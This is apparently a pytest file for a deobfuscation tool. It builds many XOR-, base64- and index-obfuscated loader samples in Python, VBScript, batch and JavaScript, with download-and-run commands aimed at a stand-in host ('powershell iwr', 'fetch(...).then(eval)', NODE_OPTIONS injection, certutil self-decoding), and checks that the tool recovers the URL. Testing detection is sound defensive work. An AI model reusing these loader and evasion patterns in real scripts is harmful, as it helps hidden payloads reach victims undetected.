"""The Python, VBScript, batch and JavaScript of the loaders of today, each one with its payload under XOR or base64: it only comes out
when the script is really followed. Every host is invented; nothing is run."""

from __future__ import annotations

import base64
import json
import sys
import time
from pathlib import Path

import pytest

from docutracex.resolve import bat_eval, js_eval, ps_eval, py_eval, runtimes, sh_eval, vbs_eval
from docutracex.resolve.sinks import Sinks

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "scripts"))
import make_samples as ms  # noqa: E402

# ruff: noqa: E501, E701, E702

M='https://factura-sync.example.net/x'
SRC=f"import urllib.request;print('{M}')"
K=b'clave7'
X=bytes(b^K[i%len(K)] for i,b in enumerate(SRC.encode())); D=repr(X); B=base64.b64encode(X).decode(); L=list(X); X5=[b^0x5a for b in SRC.encode()]
P: dict[str, str] = {}
P['class']=f"class L:\n    def __init__(self,k):\n        self.k=k\n    def d(self,b):\n        return bytes(x^self.k[i%len(self.k)] for i,x in enumerate(b))\nexec(L({K!r}).d({D}).decode())"
P['class_attr_static']=f"class L:\n    K={K!r}\n    @staticmethod\n    def d(b,k): return bytes([x^k[i%len(k)] for i,x in enumerate(b)])\n    @classmethod\n    def run(cls,b): exec(cls.d(b,cls.K))\nL.run({D})"
P['inherit_super']=f"class A:\n    def __init__(self,k): self.k=k\n    def x(self,b): return bytes(c^self.k for c in b)\nclass C(A):\n    def __init__(self):\n        super().__init__(0x5a)\n    def __call__(self,b): return self.x(b)\nexec(C()({X5}))"
P['property']=f"class L:\n    @property\n    def key(self): return 0x5a\nl=L()\nexec(bytes(b^l.key for b in {X5}).decode())"
P['generator']=f"def g(b,k):\n    i=0\n    for x in b:\n        yield x^k[i%len(k)]\n        i+=1\nexec(bytes(g({D},{K!r})))"
P['yield_from']=f"def a(b):\n    yield from (x^0x5a for x in b)\nexec(bytes(list(a({X5}))))"
P['gen_next']=f"def ks(k):\n    while True:\n        for c in k: yield c\ns=ks({K!r})\nexec(bytes(b^next(s) for b in {D}))"
P['decorator']=f"def dec(k):\n    def w(f):\n        def r(*a,**q):\n            return bytes(x^k for x in f(*a,**q))\n        return r\n    return w\n@dec(0x5a)\ndef data(): return {X5}\nexec(data())"
P['match']=f"def h(op,v):\n    match op:\n        case 'x': return v^0x5a\n        case 'n' | 'm': return v\n        case _: return 0\nexec(bytes(h('x',b) for b in {X5}))"
P['match_class']=f"def h(t):\n    match t:\n        case [int(a),*r] if a>0: return bytes(x^0x5a for x in t)\n        case {{'k':v}}: return v\nexec(h({X5}))"
P['walrus']=f"i=0;o=[]\nd={X5}\nwhile (n:=len(o))<len(d): o.append(d[n]^0x5a)\nexec(bytes(o))"
P['dataclass']=f"from dataclasses import dataclass\n@dataclass\nclass C:\n    k:int\n    d:list\n    def go(self): return bytes(x^self.k for x in self.d)\nexec(C(0x5a,{X5}).go())"
P['namedtuple']=f"from collections import namedtuple\nC=namedtuple('C','k d')\nc=C(0x5a,{X5})\nexec(bytes(x^c.k for x in c.d))"
P['enum']=f"from enum import IntEnum\nclass K(IntEnum):\n    A=0x5a\nexec(bytes(x^K.A for x in {X5}))"
P['itertools']=f"from itertools import cycle\nexec(bytes(a^b for a,b in zip({D},cycle({K!r}))))"
P['reduce_op']=f"import operator,functools\nf=functools.partial(operator.xor,0x5a)\nexec(bytes(map(f,{X5})))"
P['starmap']=f"import itertools as t,operator as o\nexec(bytes(t.starmap(o.xor,zip({D},t.cycle({K!r})))))"
P['contextmgr']=f"class C:\n    def __enter__(self): return 0x5a\n    def __exit__(self,*a): pass\nwith C() as k:\n    exec(bytes(x^k for x in {X5}))"
P['getattr_chain']=f"import builtins\ngetattr(builtins,''.join(map(chr,[101,120,101,99])))(bytes(x^0x5a for x in {X5}))"
P['int_xor_big']=f"d=int.from_bytes({D},'big')\nk=int.from_bytes(({K!r}*{len(X)})[:{len(X)}],'big')\nexec((d^k).to_bytes({len(X)},'big'))"
P['async']=f"import asyncio\nasync def m():\n    return bytes(x^0x5a for x in {X5})\nasync def main():\n    exec(await m())\nasyncio.run(main())"
P['thread']=f"import threading\ndef r(k): exec(bytes(x^k for x in {X5}))\nthreading.Thread(target=r,args=(0x5a,),daemon=True).start()"
P['tryexc']=f"try:\n    1/0\nexcept ZeroDivisionError:\n    exec(bytes(x^0x5a for x in {X5}))"
P['fstr_nested']=f"k=0x5a\nexec(f\"{{bytes(x^k for x in {X5}).decode()}}\")"
P['importlib']=f"import importlib\nb=importlib.import_module('base64')\nexec(bytes(x^y for x,y in zip(b.b64decode('{B}'),{K!r}*99)))"
P['types_func']=f"import types\nm=types.ModuleType('m')\nexec(bytes(x^0x5a for x in {X5}),m.__dict__)"
P['struct']=f"import struct\nexec(struct.pack('{len(X5)}B',*[x^0x5a for x in {X5}]))"
P['subprocess']=f"import subprocess\nsubprocess.Popen(['powershell','-c',bytes(x^0x5a for x in {X5}).decode()],creationflags=0x08000000)"
P['nonlocal']=f"def mk():\n    i=0\n    def n(k):\n        nonlocal i\n        i+=1\n        return k[(i-1)%len(k)]\n    return n\nn=mk()\nexec(bytes(b^n({K!r}) for b in {D}))"
P['slots_iter']=f"class I:\n    def __init__(self,d): self.d=d\n    def __iter__(self):\n        for x in self.d: yield x^0x5a\nexec(bytes(I({X5})))"
P['getitem']=f"class I:\n    def __getitem__(self,i): return {X5}[i]^0x5a\n    def __len__(self): return {len(X5)}\nq=I()\nexec(bytes(q[i] for i in range(len(q))))"
# VBS
cmd=f"powershell -c iwr {M}"; H=''.join('%02x'%(ord(c)^0x5a) for c in cmd); A=','.join(str(ord(c)^0x5a) for c in cmd)
R='CreateObject("WScript.Shell").Run '
V: dict[str, str] = {}
V['class']=f'Class D\nPrivate k\nPrivate Sub Class_Initialize()\nk=90\nEnd Sub\nPublic Function X(h)\nDim i,s\nFor i=1 To Len(h) Step 2\ns=s & Chr(CInt("&H" & Mid(h,i,2)) Xor k)\nNext\nX=s\nEnd Function\nEnd Class\nSet o=New D\n{R}o.X("{H}"),0'
V['class_prop']=f'Class D\nPrivate m\nPublic Property Let Key(v)\nm=v\nEnd Property\nPublic Property Get Key\nKey=m\nEnd Property\nPublic Default Function Go(a)\nDim x,s\nFor Each x In a\ns=s & Chr(x Xor m)\nNext\nGo=s\nEnd Function\nEnd Class\nDim o: Set o=New D\no.Key=90\n{R}o(Array({A})),0,False'
V['with_class']=f'Class C\nPublic a\nPublic b\nEnd Class\nSet c1=New C\nWith c1\n.a=90\n.b=Array({A})\nEnd With\nFor i=0 To UBound(c1.b)\ns=s & Chr(c1.b(i) Xor c1.a)\nNext\n{R}s'
rx=''.join('Q%dZ'%(ord(c)^0x5a) for c in cmd)
V['regexp_exec']=f'Set r=New RegExp\nr.Pattern="Q(\\d+)Z"\nr.Global=True\nFor Each m In r.Execute("{rx}")\ns=s & Chr(CInt(m.SubMatches(0)) Xor 90)\nNext\n{R}s'
V['regexp_replace']=f'Set r=CreateObject("VBScript.RegExp")\nr.Pattern="[#@]+"\nr.Global=True\n{R}r.Replace("{"#@".join(cmd)}","")'
V['regexp_value']=f'Set r=New RegExp\nr.Pattern="[0-9a-f]{{2}}"\nr.Global=1\nr.IgnoreCase=True\nSet ms=r.Execute("{H}")\nFor i=0 To ms.Count-1\ns=s & Chr(CLng("&H" & ms(i).Value) Xor 90)\nNext\n{R}s'
V['getref']=f'Function f(a)\nf=Chr(a Xor 90)\nEnd Function\nSet g=GetRef("f")\nFor Each x In Array({A})\ns=s & g(x)\nNext\n{R}s'
V['executeglobal']=f'ExecuteGlobal "Function f(a): f=Chr(a Xor 90): End Function"\nFor Each x In Array({A})\ns=s & f(x)\nNext\n{R}s'
V['dict']=f'Set d=CreateObject("Scripting.Dictionary")\nd.Add "k",90\nFor Each x In Split("{A}",",")\ns=s & Chr(CInt(x) Xor d("k"))\nNext\n{R}s'
V['arraylist']=f'Set d=CreateObject("System.Collections.ArrayList")\nFor Each x In Split("{A}",",")\nd.Add Chr(CInt(x) Xor 90)\nNext\n{R}Join(d.ToArray(),"")'
V['selectcase_fn']=f'Function k(n)\nSelect Case n Mod 3\nCase 0,1,2: k=90\nCase Else: k=0\nEnd Select\nEnd Function\na=Array({A})\ni=0\nDo Until i>UBound(a)\ns=s & Chr(a(i) Xor k(i))\ni=i+1\nLoop\n{R}s'
V['shellapp']=f'For Each x In Array({A})\ns=s & Chr(x Xor 90)\nNext\nCreateObject("Shell.Application").ShellExecute "cmd","/c " & s,"","open",0'
V['wmi']=f'For Each x In Array({A})\ns=s & Chr(x Xor 90)\nNext\nGetObject("winmgmts:\\\\.\\root\\cimv2:Win32_Process").Create s,Null,Null,p'
V['redim_pres']=f'Dim q()\nn=0\nFor Each x In Array({A})\nReDim Preserve q(n)\nq(n)=Chr(x Xor 90)\nn=n+1\nNext\n{R}Join(q,"")'
V['readself']=f"Set f=CreateObject(\"Scripting.FileSystemObject\").OpenTextFile(WScript.ScriptFullName,1)\nt=f.ReadAll\nh=Split(t,\"'##\")(2)\nFor i=1 To Len(h) Step 2\nIf Mid(h,i,1)<>vbCr And Mid(h,i,1)<>vbLf And i+1<=Len(h) Then s=s & Chr(CInt(\"&H\" & Mid(h,i,2)) Xor 90)\nNext\n{R}s\n'##{H}"
# BAT
b64=base64.b64encode(cmd.encode('utf-16le')).decode()
T: dict[str, str] = {}
T['findstr_self']='@echo off\r\nfor /f "tokens=1* delims=:" %%a in (\'findstr /b "::P" "%~f0"\') do set "c=%%b"\r\n%c%\r\nexit /b\r\n'+f'::P:{cmd}\r\n'
T['findstr_self2']='@echo off\r\nfor /f "tokens=2 delims=#" %%a in (\'findstr /r "^rem#" "%~f0"\') do %%a\r\nexit /b\r\n'+f'rem#{cmd}\r\n'
T['findstr_concat']='@echo off\r\nsetlocal enabledelayedexpansion\r\nset p=\r\nfor /f "delims=" %%a in (\'findstr /b ":::" "%~f0"\') do (\r\nset l=%%a\r\nset p=!p!!l:~3!\r\n)\r\n!p!\r\nexit /b\r\n'+''.join(f':::{cmd[i:i+9]}\r\n' for i in range(0,len(cmd),9))
T['type_findstr']='@echo off\r\nfor /f "tokens=2 delims=|" %%a in (\'type "%~f0" ^| findstr /c:"@@|"\') do start "" /b %%a\r\ngoto :eof\r\n'+f'@@|{cmd}\r\n'
T['ps_self']=f"@echo off\r\npowershell -nop -w hidden -c \"$l=[IO.File]::ReadAllLines('%~f0');foreach($x in $l){{if($x.StartsWith('::~')){{iex ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($x.Substring(3))))}}}}\"\r\nexit /b\r\n::~{b64}\r\n"
T['more_skip']='@echo off\r\nfor /f "skip=4 delims=" %%a in (%~f0) do %%a\r\nexit /b\r\nrem\r\n'+cmd+'\r\n'
T['forfiles']=f'forfiles /p C:\\Windows\\System32 /m notepad.exe /c "cmd /c {cmd}"'
T['alphabet']='@echo off\r\nset a=abcdefghijklmnopqrstuvwxyz0123456789-:/. \r\n'+''.join('%a:~{},1%'.format('abcdefghijklmnopqrstuvwxyz0123456789-:/. '.index(c)) for c in cmd)
T['call_set_idx']='@echo off\r\nsetlocal enabledelayedexpansion\r\nset a=abcdefghijklmnopqrstuvwxyz0123456789-:/. \r\nset r=\r\nfor %%i in ('+' '.join(str('abcdefghijklmnopqrstuvwxyz0123456789-:/. '.index(c)) for c in cmd)+') do set r=!r!!a:~%%i,1!\r\n!r!'
T['xor_seta']='@echo off\r\nsetlocal enabledelayedexpansion\r\nset "a='+''.join(chr(i) for i in range(32,127) if chr(i) not in '"!%^&<>|')+'"\r\nset r=\r\nfor %%i in ('+' '.join(str([chr(i) for i in range(32,127) if chr(i) not in '"!%^&<>|'].index(c)^23) for c in cmd)+') do (\r\nset /a n=%%i^^23\r\nfor %%n in (!n!) do set r=!r!!a:~%%n,1!\r\n)\r\n!r!'
T['findstr_file_out']='@echo off\r\nfindstr /b /c:"$" "%~f0" > "%temp%\\a.ps1"\r\npowershell -ep bypass -f "%temp%\\a.ps1"\r\nexit /b\r\n'+f'$u="{M}"\r\n$x=iwr $u\r\n'
T['certutil_self']='@echo off\r\ncertutil -f -decode "%~f0" "%temp%\\a.bat" >nul\r\n"%temp%\\a.bat"\r\nexit /b\r\n-----BEGIN CERTIFICATE-----\r\n'+base64.b64encode(cmd.encode()).decode()+'\r\n-----END CERTIFICATE-----\r\n'


def _said(s: Sinks) -> str:
    return "\n".join(x.data if isinstance(x.data, str) else x.data.decode("latin-1") for x in s.stages) + str(s.downloads) + str(s.steps)


@pytest.mark.parametrize("name", list(P))
def test_python(name: str) -> None:
    compile(P[name], name, "exec")
    assert M in _said(py_eval.resolve(P[name]))


@pytest.mark.parametrize("name", list(V))
def test_vbscript(name: str) -> None:
    assert M in _said(vbs_eval.resolve(V[name]))


@pytest.mark.parametrize("name", list(T))
def test_batch(name: str) -> None:
    assert M in _said(bat_eval.resolve(T[name]))


# --- Python, one by one --------------------------------------------------------------------------------------------------------------

@pytest.mark.parametrize(("code", "want"), [
    ("def f():\n    x = yield 1\n    yield x * 2\ng = f()\nnext(g)\nr = g.send(21)", 42),
    ("def f():\n    try:\n        yield 1\n        raise KeyError('a')\n    except KeyError:\n        yield 2\nr = list(f())", [1, 2]),
    ("a = 1\ndef f():\n    global a\n    a = 5\nf()\nr = a", 5),
    ("r = [f(2) for f in [lambda x, k=k: x * k for k in range(3)]]", [0, 2, 4]),
    ("class A:\n    n = 2\n    def __getattr__(self, k): return k * self.n\nr = A().xy", "xyxy"),
    ("class A:\n    @property\n    def v(self): return self._v\n    @v.setter\n    def v(self, x): self._v = x + 1\na = A()\na.v = 4\nr = a.v", 5),
    ("class A:\n    def f(self): return 1\nclass B(A):\n    def f(self): return super().f() + 1\nclass C(B):\n    def f(self): return super().f() + 1\nr = C().f()", 3),
    ("class E(Exception): pass\ntry:\n    raise E('x', 7)\nexcept ValueError:\n    r = 0\nexcept E as e:\n    r = e.args[1]", 7),
    ("try:\n    raise ValueError('hola')\nexcept (KeyError, ValueError) as e:\n    r = str(e.args[0])", "hola"),
    ("from contextlib import contextmanager\n@contextmanager\ndef c():\n    yield 9\nwith c() as r: pass", 9),
    ("import itertools as t\nr = list(t.islice(t.chain([1], t.count(5)), 3))", [1, 5, 6]),
    ("import functools\nr = functools.reduce(lambda a, b: a ^ b, [1, 2, 4])", 7),
    ("r = isinstance(b'a', (int, bytes)) and not isinstance('a', bytes)", True),
    ("class S:\n    def __init__(self): self.i = 0\n    def __iter__(self): return self\n    def __next__(self):\n        self.i += 1\n        if self.i > 3: raise StopIteration\n        return self.i\nr = list(S())", [1, 2, 3]),
    ("T = type('T', (), {'k': 3, 'f': lambda self: self.k})\nr = T().f()", 3),
    ("match {'op': 'a', 'v': [1, 2, 3]}:\n    case {'op': 'b'}: r = 0\n    case {'op': 'a', 'v': [x, *rest]} if x: r = rest", [2, 3]),
    ("from enum import Enum\nclass K(Enum):\n    A = 5\n    B = 6\nr = K.B.value + K(5).value + len(list(K))", 13),
    ("d = [3, 1]\nr = [y for x in d if (y := x * 2) > 2]", [6]),
])
def test_what_python_gives(code: str, want: object) -> None:
    scope: dict = {}
    exec(code, scope)                                    # our own snippets: Python itself says what is right
    assert scope["r"] == want
    it = py_eval.Interp(Sinks("python"), code)
    it.run(code)
    assert it.g["r"] == want and not it.errors


def test_a_library_object_is_not_a_hidden_call() -> None:
    s = py_eval.resolve("import argparse\np = argparse.ArgumentParser()\np.add_argument('--a')\nclass V(p.x):\n    pass\nV().go()")
    assert not s.unresolved


# --- VBScript, batch ------------------------------------------------------------------------------------------------------------------

def test_two_objects_do_not_share_their_fields() -> None:
    s = vbs_eval.resolve('Class A\nPublic n\nPublic Sub S(x)\nn = x\nEnd Sub\nPublic Function G()\nG = Me.n\nEnd Function\nEnd Class\nSet a1 = New A\nSet a2 = New A\na1.S "https://a.example/uno"\na2.S "dos"\n'
                         'CreateObject("WScript.Shell").Run "cmd /c echo " & a1.G() & a2.G()')
    assert "https://a.example/unodos" in _said(s) and not s.errors


@pytest.mark.parametrize(("command", "want"), [
    ('findstr /b "a" x.txt', "ab"), ('findstr /v /b "a b" x.txt', "3c"), ("findstr /r \"^[0-9]c$\" x.txt", "3c"), ('findstr /n /c:"3c" x.txt', "3:3c"), ('find "b" x.txt', "ab\nbb"),
    ('type x.txt ^| find /v "b"', "3c"), ('more +2 x.txt', "3c"), ('findstr /i "AB" x.txt', "ab"), ('findstr /l "." x.txt', ""),
])
def test_what_a_command_prints(command: str, want: str) -> None:
    it = bat_eval.Interp(Sinks("batch"), "")
    it.store("x.txt", "ab\nbb\n3c", False, (), "test")
    assert (it.output_of(command, []) or "").strip() == want


def test_the_rest_of_a_line_is_kept_as_it_is() -> None:
    s = bat_eval.resolve('@echo off\r\nfor /f "tokens=1* delims=:" %%a in ("k:curl https://a.example:8443/x  -o y") do %%b')
    assert "https://a.example:8443/x" in _said(s)


# --- Node, Bun, Deno ------------------------------------------------------------------------------------------------------------------

CODE = f"fetch('{M}').then(r => r.text()).then(eval)"
C64 = base64.b64encode(CODE.encode()).decode()


@pytest.mark.parametrize(("engine", "script"), [
    (js_eval, f"process.env.NODE_OPTIONS='--import data:text/javascript;base64,'+'{C64}';"),
    (js_eval, f"require('child_process').spawn('node',['a.js'],{{env:{{...process.env,NODE_OPTIONS:'--import=data:text/javascript;base64,{C64}'}}}});"),
    (js_eval, f"require('child_process').spawn(process.execPath,['-e',Buffer.from('{C64}','base64').toString()]);"),
    (js_eval, f"Bun.spawn(['bun','-e',atob('{C64}')]);"), (js_eval, f"new Deno.Command('deno',{{args:['eval',atob('{C64}')]}}).spawn();"),
    (js_eval, f"import {{ write }} from 'bun'; await write('/tmp/a.js', atob('{C64}'));"),
    (bat_eval, f"set NODE_OPTIONS=--import data:text/javascript;base64,{C64}\r\nnode a.js"), (sh_eval, f'export NODE_OPTIONS="--import data:text/javascript;base64,{C64}"'),
    (sh_eval, f'node --import "data:text/javascript;base64,{C64}" x.js'), (ps_eval, f'$env:NODE_OPTIONS="--import data:text/javascript;base64,{C64}"'),
])
def test_code_given_to_node(engine, script: str) -> None:  # noqa: ANN001
    assert any(CODE in (x.data if isinstance(x.data, str) else x.data.decode()) for x in engine.resolve(script).stages)


@pytest.mark.parametrize("value", ["--max-old-space-size=4096", "--require ./tracing.js", "--import dd-trace/register.js", ""])
def test_ordinary_node_options(value: str) -> None:
    from docutracex.parsers import script_rules as sr
    s = Sinks("batch")
    assert not runtimes.node_options(s, value) and not s.stages
    assert "cmd_node_options" not in {h["rule"] for h in sr.scan(f"set NODE_OPTIONS={value}", sr.BAT)}


# --- the samples, and what is made to hurt --------------------------------------------------------------------------------------------

@pytest.mark.parametrize(("engine", "make", "want"), [
    (py_eval, ms.py_modern_loader_py, "estado.py"), (vbs_eval, ms.vbs_class_loader_vbs, "estado.txt"), (bat_eval, ms.bat_findstr_self_bat, "estado.ps1"), (js_eval, ms.node_options_js, "estado.js"),
])
def test_the_samples(engine, make, want: str) -> None:  # noqa: ANN001
    assert f"https://factura-sync.example.net/{want}" in _said(engine.resolve(make().decode()))


def _peak() -> int:
    """The most memory used so far, in KiB (0 on Windows, which does not say it this way)."""
    if sys.platform == "win32":
        return 0
    import resource
    return resource.getrusage(resource.RUSAGE_SELF).ru_maxrss


@pytest.mark.parametrize("code", [
    "def g():\n    while True: yield 1\nexec(bytes(g()))",
    "import itertools\nx = list(itertools.count())",
    "import itertools\nx = sum(itertools.cycle([1]))",
    "class A:\n    def __init__(self): self.a = A()\nA()",
    "class A:\n    def __len__(self): return 10**18\nx = bytes(len(A()))",
    "class A:\n    def __getitem__(self, i): return 1\nx = list(A())",
    "class A:\n    def __getattr__(self, k): return getattr(self, k + 'a')\nA().b",
    "def d(f): return d(f)\n@d\ndef g(): pass",
    "def g(n):\n    yield from g(n + 1)\nlist(g(0))",
    "import itertools\nx = list(itertools.product(range(10**6), repeat=8))",
    "import itertools\nx = list(itertools.accumulate(['a' * 10**6] * 10**4))",
    "from collections import deque\nd = deque(maxlen=10**9)\nwhile 1: d.append(b'a' * 10**6)",
    "class M(type): pass\n" + "".join(f"class C{i}({'M' if not i else f'C{i - 1}'}): pass\n" for i in range(400)) + "C399()",
])
def test_python_made_to_hurt(code: str) -> None:
    t = time.monotonic()
    before = _peak()
    py_eval.resolve(code)
    assert time.monotonic() - t < 70 and _peak() - before < 3 << 20      # KiB: 3 GB


def test_other_scripts_made_to_hurt() -> None:
    t = time.monotonic()
    vbs_eval.resolve('Class A\nPublic b\nPrivate Sub Class_Initialize()\nSet b = New A\nEnd Sub\nEnd Class\nSet x = New A')
    vbs_eval.resolve('Set r = New RegExp\nr.Pattern = "."\nr.Global = True\ns = String(200000, "a")\nFor Each m In r.Execute(s)\nx = x + 1\nNext')
    bat_eval.resolve("@echo off\r\n" + "for /f %%a in ('findstr /r \".*.*.*b\" \"%~f0\"') do echo %%a\r\n" * 60 + "a" * 20_000)
    js_eval.resolve("for(;;) Bun.spawn(['node','-e','x'.repeat(1e6)])")
    assert time.monotonic() - t < 200
